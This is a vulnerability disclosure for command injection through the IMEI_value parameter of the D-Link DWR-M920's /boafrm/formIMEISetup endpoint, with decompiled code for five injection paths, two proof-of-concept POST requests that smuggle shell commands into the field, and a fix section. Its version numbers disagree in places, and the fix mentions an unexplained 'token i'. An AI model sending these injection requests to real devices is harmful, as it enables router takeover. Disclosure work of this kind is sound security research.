# vendor: D-Link

product: DWR-M920

version: v1.1.5、V1.1.7

type: Command Injection


# Vulnerability Description

A vulnerability has been found in D-Link DWR-M920 V1.1.50、V1.1.70. This vulnerability can be triggered through the route **/boafrm/formIMEISetup**. The manipulation of the argument **IMEI_value** leads to command injection. The attack is possible to be carried out remotely. The exploit has been disclosed to the public and may be used.

**Note**: The injection paths are gated by MIB module ID checks (sub_412DA0). On a device with a supported modem module (Quectel, Fibocom, etc.), the corresponding path becomes active and the injection is exploitable. The FirmAE emulation does not have the required MIB keys populated, so live verification was not possible in the emulated environment. The vulnerability is confirmed via static code analysis.


# Vulnerability Details

v1.1.50:

The **sub_41D538** function retrieves the **IMEI_value** parameter from the user request. The parameter is passed to the sprintf function without any sanitization, and the result is passed to the system function, which may cause command injection.

There are **5 independent injection paths** in the same handler, each gated by different MIB module/lookup ID pairs:

**Path 1** — Quectel EGMR (MIB: 11388/24581):

```c
v2 = sub_40FF3C(a1, "IMEI_value", "");
sprintf(v6, "at-cmd 'at+egmr=1,7,\"%s\"'", v2);
MEMORY[0x491B90](v6);  // → system()
```

**Path 2** — GSN (MIB: 11447/1):

```c
sprintf(v6, "at-cmd 'AT+GSN=\"%s\"'", v2);
sub_41D4B8(v6, v5);  // → system()
```

**Path 3** — LCTSN (MIB: 11758/19799~19800):

```c
sprintf(v6, "at-cmd 'at+lctsn=1,7,\"%s\"'", v2);
sub_41D4B8(v6, v5);  // → system()
```

**Path 4** — MRD_IMEI (MIB: 4742/20029):

```c
sprintf(v6, "at-cmd 'AT*MRD_IMEI=W,0101,12NOV2010,%s'", v2);
MEMORY[0x491B90](v6);  // → system()
```

**Path 5** — SIMEI (MIB: 7694/36881):

```c
sprintf(v6, "at-cmd AT+SIMEI=%s", v2);
sub_41D4B8(v6, v5);  // → system()
```

v1.1.70:

The **sub_41D538** function (same address) has identical code structure with all 5 injection paths present.


# Reproduction

When a supported modem module is present, visit `http://<target>/imei.htm` and send the PoC.

For Path 5 (AT+SIMEI, no quoting around IMEI value — simplest exploitation):

poc1:

command injection

```
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.145.157:8080
Content-Length: 75
Cache-Control: max-age=0
Origin: http://192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: text/html,application/xhtml+xml
Referer: http://192.168.145.157:8080/imei.htm
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: webuicookie=<session>
Connection: close

IMEI_value=; ls > /tmp/imei_pwned #&submit-url=/imei.htm
```

For Path 1/2/3 (single-quote breakout required):

poc2:

command injection

```
POST /boafrm/formIMEISetup HTTP/1.1
Host: 192.168.145.157:8080
Content-Type: application/x-www-form-urlencoded
Cookie: webuicookie=<session>

IMEI_value='; ls > /tmp/imei_pwned #&submit-url=/imei.htm
```


# fix

Do not pass untrusted input directly to `system()`. Instead, validate and sanitize the token `i`:

- IMEI_value should be validated to contain only decimal digits (0-9), as a valid IMEI is a 15-digit number.
- Reject any input containing shell metacharacters (`;`, `|`, `&`, `$`, `` ` ``, `'`, `"`, `(`, `)`, `<`, `>`, etc.).
- If possible, avoid `system()` entirely and use a safer API (e.g., `execve` with explicit arguments, or a dedicated library function for AT commands).
